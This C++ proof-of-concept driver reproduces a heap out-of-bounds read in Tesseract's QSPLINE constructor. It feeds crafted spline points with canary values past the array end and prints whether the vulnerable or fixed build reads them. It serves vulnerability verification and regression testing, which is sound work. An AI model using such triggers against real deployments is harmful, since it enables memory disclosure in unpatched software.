// poc.cpp — driver that reproduces the tesseract QSPLINE heap out-of-bounds
// READ (CWE-125) deterministically, using the exact inputs from upstream's own
// regression test (unittest/quspline_test.cc, commit de9252bb) and from the
// OSS-Fuzz report (issue 591595917).
//
// The QSPLINE constructor takes `pointcount` points. The OSS-Fuzz test case
// produces a spline whose LAST segment starts *after* the last point (the two
// last points sit at x=-22 while the rounded segment boundary is x=-21). In
// that segment `pointindex == pointcount`, so the vulnerable constructor reads
// xpts[pointcount] / ypts[pointcount] — one element past the caller's array.
//
// We demonstrate this WITHOUT ASan: we put a controlled "canary" in the slot
// immediately after the `pointcount` points and show that, in the VULNERABLE
// build, the spline's value at x=-21 DEPENDS on that canary (the out-of-bounds
// bytes are read and folded into the least-squares fit), whereas the FIXED
// build produces a value independent of the canary (the guard short-circuits
// before the OOB read).
#include "tess.h"

#include <cstdio>

using tesseract::QSPLINE;

static double last_segment_y(int canary, double x) {
  // Values from OSS-Fuzz issue 591595917 / unittest/quspline_test.cc.
  // segcount=9 segments, pointcount=10 points; the arrays carry ONE extra
  // element (the "canary") at index 10, i.e. exactly where the constructor
  // reads out of bounds.
  int xstarts[] = {-310, -279, -246, -237, -208, -155, -113, -70, -21, -21};
  int xpts[]     = {-309, -251, -242, -234, -184, -128, -100, -61, -22, -22, canary};
  int ypts[]     = {-159, -156, -159, -156, -159, -155, -159, -155, -143, -155, canary};
  QSPLINE spline(xstarts, 9, xpts, ypts, 10, 2);
  return spline.y(x);
}

int main() {
  double a21 = last_segment_y(+1000, -21.0);
  double b21 = last_segment_y(-1000, -21.0);
  double diff = a21 - b21;

  printf("QSPLINE constructor, last segment starts after the last point\n");
  printf("  canary=+1000 -> y(-21) = %.9f\n", a21);
  printf("  canary=-1000 -> y(-21) = %.9f\n", b21);
  printf("  diff                = %.9f\n", diff);

#if TESS_FIXED
  // Fixed build: the `pointindex < pointcount` guard short-circuits the
  // interpolation, so the result does NOT depend on the out-of-bounds slot.
  printf("FIXED: y(-21) is independent of the out-of-bounds element.\n");
  if (diff == 0.0) {
    printf("NO-OOB-READ (fixed): diff = 0\n");
    return 0;
  }
  printf("UNEXPECTED: fixed build still leaks (diff != 0)\n");
  return 1;
#else
  // Vulnerable 5.5.5 build: the out-of-bounds element IS read and folded into
  // the spline, so the value depends on the canary.
  printf("VULNERABLE: y(-21) depends on the out-of-bounds element.\n");
  if (diff != 0.0) {
    printf("OOB-READ-CONFIRMED: spline reads xpts[pointcount]/ypts[pointcount] (diff = %.9f)\n", diff);
    return 0;
  }
  printf("UNEXPECTED: vulnerable build did not show the OOB read\n");
  return 1;
#endif
}
